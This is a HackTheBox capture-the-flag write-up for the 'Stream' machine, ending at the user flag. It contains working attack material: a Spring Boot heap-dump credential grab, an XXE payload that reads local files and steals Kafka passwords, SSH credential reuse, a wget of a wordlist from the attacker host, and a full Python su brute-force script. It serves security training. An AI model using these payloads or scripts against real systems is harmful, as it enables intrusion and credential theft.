# Stream — HackTheBox Writeup

![Difficulty](https://img.shields.io/badge/Difficulty-Medium-orange)
![OS](https://img.shields.io/badge/OS-Linux-blue)
![Category](https://img.shields.io/badge/Category-Web%20%7C%20XXE%20%7C%20Credential%20Reuse%20%7C%20Lateral%20Movement-red)
![Status](https://img.shields.io/badge/Status-In%20Progress-yellow)

---

## Overview

Stream is a **Medium** Linux box from Season 12, built around an airport-themed **AIDX flight-leg ingestion pipeline**. The initial foothold is a chain of information disclosure bugs — a Spring Boot heap dump leaking ClickHouse credentials, and an XXE in the XML parser that turns into a full file-read oracle. That oracle steals Kafka SASL credentials, which are reused for SSH. Lateral movement to the `martin_cole` user yields the user flag.

```
Spring Boot /actuator/heapdump → ClickHouse credentials (svc_events)
  └─► ClickHouse (partner_feed.*) → XXE file-read oracle via AIDX ingest
        └─► Kafka server.properties → SASL credentials (svc-infra)
              └─► SSH as svc-infra
                    └─► su brute-force → martin_cole → user flag
                          └─► Privilege Escalation → root  ← (In Progress)
```

> **Note:** This writeup stops at the **User Flag**. The Privilege Escalation / Root Flag section is currently under study and marked as **In Progress** below.

---

## Environment Variables

Set these once before running any command in this writeup:

```bash
export TARGET_IP="<TARGET_IP>"        # victim host
export HOST="htb-airport.htb"
export API_HOST="api.htb-airport.htb"
export DB_HOST="db.htb-airport.htb"
export LHOST="<LHOST>"                # attacker host (tun0)
```

---

## 1. Recon

```bash
nmap -sC -sV -p- -T4 "$TARGET_IP"
```

```text
PORT     STATE SERVICE  VERSION
22/tcp   open  ssh      OpenSSH 9.6p1 Ubuntu 3ubuntu13.19
80/tcp   open  http     nginx 1.24.0 (Ubuntu)
8081/tcp open  http     uvicorn — AIDX flight-leg ingest service
```

- **Port 22** — SSH
- **Port 80** — nginx, routing by `Host` header
- **Port 8081** — a Python ASGI app exposed directly — the AIDX ingest API

### 1.1 — Virtual Host Discovery

The nginx server on port 80 routes by `Host` header. The box's theme hints at two vhosts:

```bash
curl -s http://$TARGET_IP/ -H "Host: $API_HOST"
curl -s http://$TARGET_IP/ -H "Host: $DB_HOST"
```

- **`api.htb-airport.htb`** → Spring Boot gateway
- **`db.htb-airport.htb`** → ClickHouse HTTP interface

Add them to `/etc/hosts`:

```bash
echo "$TARGET_IP $HOST $API_HOST $DB_HOST" | sudo tee -a /etc/hosts
```

---

## 2. Initial Access — Spring Boot Heapdump

### 2.1 — Actuator Exposure

Spring Boot Actuator exposes diagnostic endpoints — including a **heap dump** — when enabled:

```bash
curl -s http://$TARGET_IP/actuator -H "Host: $API_HOST"
```

```json
{
  "_links": {
    "self": {"href": "..."},
    "health": {"href": "..."},
    "heapdump": {"href": "..."}
  }
}
```

Download the heap dump:

```bash
curl -s http://$TARGET_IP/actuator/heapdump -H "Host: $API_HOST" -o /tmp/heap.bin
```

> A Java heap dump contains every live object — including datasource passwords loaded into memory as plain strings.

### 2.2 — Extracting Credentials

```bash
strings -n 6 /tmp/heap.bin | grep -iE 'clickhouse|jdbc|password|user' | sort -u
```

Key findings:

```text
Hikari datasource config:
  username: svc_events
  password: <SVC_EVENTS_PASSWORD>
  JDBC URL: jdbc:clickhouse://127.0.0.1:8123/partner_feed
```

The credentials authenticate to **ClickHouse** as the `svc_events` user.

---

## 3. ClickHouse Enumeration

ClickHouse speaks HTTP on port **8123** internally, reachable through the `db.htb-airport.htb` vhost:

```bash
CH="http://$TARGET_IP:8123/?user=svc_events&password=<SVC_EVENTS_PASSWORD>"

curl -s "$CH" --data-binary "SELECT currentUser()"
curl -s "$CH" --data-binary "SHOW DATABASES"
curl -s "$CH" --data-binary "SHOW TABLES FROM partner_feed"
```

```text
partner_feed
flightleg_raw
flightleg_json
flightleg_raw_kafka
flightleg_json_kafka
```

Check grants:

```bash
curl -s "$CH" --data-binary "SHOW GRANTS FOR svc_events"
```

```text
GRANT SELECT, INSERT ON partner_feed.* TO svc_events
```

**Narrow, but enough** — we can read the parser's output, which turns out to be the exfiltration sink of the AIDX pipeline.

---

## 4. XXE — The File-Read Oracle

### 4.1 — The Pipeline

The ingest API on port 8081 (`/feeds/aidx`) accepts XML and publishes it raw to a Kafka topic. A downstream parser worker (`lxml`) consumes the topic, validates it, and writes JSON output to ClickHouse.

The parser's configuration:

```python
def _plain_parser() -> etree.XMLParser:
    return etree.XMLParser(
        load_dtd=True,
        resolve_entities=True,
        no_network=False
    )
```

**Classic XXE** — DTD loading on, entity expansion on, no network restriction. Any XML that reaches the parser becomes a **file-read primitive**.

### 4.2 — Crafting the Payload

Instead of out-of-band exfiltration, the entity value is inlined into the parsed XML and travels through the JSON topic into ClickHouse — where we can simply `SELECT` it back:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE IATA_AIDX_FlightLegNotifRQ [
  <!ENTITY ext SYSTEM "file:///etc/passwd">
]>
<ns0:IATA_AIDX_FlightLegNotifRQ
    xmlns:ns0="http://www.iata.org/IATA/2007/00"
    Version="22.1"
    TimeStamp="2026-10-16T00:00:00Z"
    TransactionIdentifier="xxe-1">
  <ns0:Originator Code="TS" CodeContext="3"/>
  <ns0:FlightLeg>
    <ns0:LegIdentifier>AB123</ns0:LegIdentifier>
    <ns0:RemarkFreeText>&ext;</ns0:RemarkFreeText>
  </ns0:FlightLeg>
</ns0:IATA_AIDX_FlightLegNotifRQ>
```

Send it:

```bash
curl -s -X POST http://$TARGET_IP:8081/feeds/aidx \
  -H 'Content-Type: application/xml' \
  --data-binary @/tmp/xxe.xml
```

### 4.3 — Reading the File Back

The parser writes its canonicalized JSON output to `partner_feed.flightleg_json`. Read it back:

```bash
curl -s -G "http://$TARGET_IP/" \
  -H "Host: $DB_HOST" \
  -H "X-ClickHouse-User: svc_events" \
  -H "X-ClickHouse-Key: <SVC_EVENTS_PASSWORD>" \
  --data-urlencode "query=SELECT event FROM partner_feed.flightleg_json WHERE transaction_id='xxe-1' ORDER BY ingested DESC LIMIT 1 FORMAT JSONEachRow" \
  | jq -r '.event | fromjson | .leg.all_fields.RemarkFreeText'
```

This "read oracle" reads **any file readable by the parser worker** — every hit is a valid finding, no OOB listener required.

---

## 5. Kafka Config Leak → SSH as svc-infra

Target the Kafka broker configuration:

```bash
# change the entity path in the XML
SYSTEM "file:///opt/kafka_2.13-4.3.1/config/server.properties"
```

The XXE oracle returns the file contents. The relevant lines:

```properties
sasl.enabled.mechanisms=PLAIN
listener.name.sasl_plaintext.plain.sasl.jaas.config=\
  org.apache.kafka.common.security.plain.PlainLoginModule required \
  user_svc_infra="<SVC_INFRA_PASSWORD>";
```

The **JAAS bootstrap line** contains the plaintext Kafka password — and the machine's local account `svc-infra` reuses it:

```bash
sshpass -p '<SVC_INFRA_PASSWORD>' ssh svc-infra@"$TARGET_IP"
```

> Password reuse confirmed ✅

```text
svc-infra@stream:~$ id
uid=1000(svc-infra) gid=1000(svc-infra) groups=1000(svc-infra),100(users)
```

---

## 6. Lateral Movement — svc-infra → martin_cole

### 6.1 — Local Enumeration

```bash
cat /etc/passwd | grep '/bin/bash'
```

```text
root:x:0:0:root:/root:/bin/bash
svc-infra:x:1000:1000::/home/svc-infra:/bin/bash
martin_cole:x:1001:1001::/home/martin_cole:/bin/bash
```

`/home/martin_cole` is `drwxr-x---` — unreadable. No `user.txt` in `svc-infra`'s home. Sudo denied.

### 6.2 — Brute-Forcing `su` (No Lockout)

Before brute-forcing, confirm there is **no account lockout**:

```bash
cat /etc/security/faillock.conf
grep -rE 'pam_faillock|pam_tally2' /etc/pam.d/
```

Both mechanisms are absent — so passwords can be sprayed without risking a lockout.

Transfer `rockyou.txt` from the attacker host:

```bash
# On Kali
cd /usr/share/wordlists && python3 -m http.server 8888

# On target
wget http://$LHOST:8888/rockyou.txt -O /tmp/rockyou.txt
```

`su` refuses to read passwords from a pipe — it requires a **TTY**. The standard trick is `pty.fork()` to spawn the child in a pseudo-terminal:

```python
# /tmp/rock.py
import pty, os, time, select

WORDLIST = "/tmp/rockyou.txt"
TARGET   = "martin_cole"

def try_pw(pw):
    pid, fd = pty.fork()
    if pid == 0:
        os.execvp("su", ["su", "-", TARGET])

    # Wait for the "Password:" prompt before writing
    buf = b""
    t = time.time() + 3
    while time.time() < t:
        r, _, _ = select.select([fd], [], [], 0.1)
        if r:
            try:
                buf += os.read(fd, 4096)
            except OSError:
                break
        if b"assword" in buf:
            break

    try:
        os.write(fd, pw.encode() + b"\n")
    except OSError:
        pass

    # Read the authentication result
    out = b""
    t = time.time() + 1.0
    while time.time() < t:
        r, _, _ = select.select([fd], [], [], 0.1)
        if not r:
            continue
        try:
            chunk = os.read(fd, 4096)
        except OSError:
            break
        if not chunk:
            break
        out += chunk
        if b"Authentication failure" in out:
            break

    # Success check: send a marker command
    if b"Authentication failure" not in out:
        try:
            os.write(fd, b"echo X_MARK_$((7*7))\n")
        except OSError:
            pass
        res = b""
        t = time.time() + 1.0
        while time.time() < t:
            r, _, _ = select.select([fd], [], [], 0.1)
            if r:
                try:
                    res += os.read(fd, 4096)
                except OSError:
                    break
        if b"X_MARK_49" in res:
            return True
    return False

with open(WORDLIST, "rb") as f:
    for line in f:
        pw = line.strip().decode(errors="ignore")
        if try_pw(pw):
            print(f"[+] Password found: {pw}")
            break
```

Run it:

```bash
python3 /tmp/rock.py
```

---

## 7. User Flag

Switch to `martin_cole` with the recovered password and grab the flag:

```bash
su - martin_cole
cat ~/user.txt
```

```text
<USER_FLAG>
```

---

## 8. Privilege Escalation — Root Flag

> 🚧 **In Progress** — this section is currently under study and will be added once fully verified.

---

## 9. Lessons Learned

- **Actuator heapdumps are credential goldmines.** A single `GET /actuator/heapdump` without authentication leaked the ClickHouse datasource password — no cracking, no guessing.
- **XXE doesn't need out-of-band exfiltration.** When the parser output lands in a database you can read, the database itself becomes the exfiltration channel. No listener, no DNS callback — just a `SELECT`.
- **Credential reuse bridges Kafka and Linux accounts.** The Kafka SASL password for `svc_infra` was reused as the local `svc-infra` SSH password — one leaked config file unlocked a shell.
- **Check for account lockout before brute-forcing.** `faillock` and `pam_tally2` were both absent — so `su` could be sprayed against `rockyou.txt` without risking a lockout.
- **`su` requires a TTY.** Piping passwords to `su` doesn't work — a Python `pty.fork()` wrapper is the reliable way to brute-force local accounts.
- **The box name is a hint.** `Stream` → streaming data pipeline → Kafka + ClickHouse + XML ingestion. Always pay attention to the machine name when it points at a specific architecture.

---

---

> 🚧 **In Progress** — Privilege Escalation / Root Flag section is currently under study.
